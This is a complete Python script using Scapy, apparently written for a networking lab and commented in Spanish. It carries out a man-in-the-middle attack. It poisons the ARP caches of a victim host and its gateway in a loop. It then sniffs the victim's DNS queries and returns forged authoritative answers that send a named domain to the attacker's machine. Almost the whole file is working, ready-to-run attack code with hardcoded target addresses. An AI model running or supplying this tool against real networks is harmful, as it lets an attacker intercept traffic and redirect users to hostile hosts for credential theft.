#!/usr/bin/env python3
import sys
import time
from scapy.all import ARP, send, sniff, DNS, DNSRR, IP, UDP

# === CONFIGURACIÓN DEL LABORATORIO ===
IP_VICTIMA = "202.121.20.13"
IP_GATEWAY = "202.121.20.1"
IP_ATACANTE = "202.121.20.10"  # Tu IP de Kali
DOMINIO_OBJETIVO = b"itla.edu.do"
INTERFAZ = "eth0"
# =====================================

def arp_poison(ip_destino, ip_plantada):
    """ Envia un paquete ARP falso para engañar al objetivo """
    # op=2 significa ARP Reply (respuesta)
    paquete = ARP(op=2, pdst=ip_destino, psrc=ip_plantada)
    send(paquete, verbose=False)

def dns_responder(packet):
    """ Intercepta consultas DNS y responde con la IP local """
    # Verificar si el paquete tiene capa DNS y es una consulta (opcode 0)
    if packet.haslayer(DNS) and packet[DNS].qr == 0:
        qname = packet[DNS].qd.qname
        
        # Si la consulta contiene nuestro dominio objetivo
        if DOMINIO_OBJETIVO in qname:
            print(f"[+] Consulta detectada para {qname.decode()}. Enviando IP falsa...")
            
            # Construir la respuesta DNS spoofed
            spoofed_pkt = (
                IP(dst=packet[IP].src, src=packet[IP].dst) /
                UDP(dport=packet[UDP].sport, sport=packet[UDP].dport) /
                DNS(
                    id=packet[DNS].id,
                    qr=1, # 1 = Respuesta
                    aa=1, # Respuesta autoritativa
                    qd=packet[DNS].qd,
                    an=DNSRR(rrname=qname, ttl=10, rdata=IP_ATACANTE) # Registro A falso
                )
            )
            send(spoofed_pkt, verbose=False)

def main():
    print(f"[*] Iniciando ataque contra {IP_VICTIMA}...")
    print("[*] Presiona Ctrl+C para detener y limpiar.")
    
    try:
        while True:
            # Envenenar a la víctima (decirle que somos el router)
            arp_poison(IP_VICTIMA, IP_GATEWAY)
            # Envenenar al router (decirle que somos la víctima)
            arp_poison(IP_GATEWAY, IP_VICTIMA)
            
            # Escuchar por peticiones DNS UDP (puerto 53) provenientes de la víctima
            sniff(iface=INTERFAZ, filter=f"udp port 53 and src {IP_VICTIMA}", prn=dns_responder, count=1, timeout=2)
            time.sleep(1)
            
    except KeyboardInterrupt:
        print("\n[-] Deteniendo el ataque. Restaurando la red...")
        # Restaurar enviando los datos reales (Scapy busca las MACs reales automáticamente)
        send(ARP(op=2, pdst=IP_VICTIMA, psrc=IP_GATEWAY), count=5, verbose=False)
        send(ARP(op=2, pdst=IP_GATEWAY, psrc=IP_VICTIMA), count=5, verbose=False)
        print("[+] Red restaurada de forma segura.")

if __name__ == "__main__":
    main()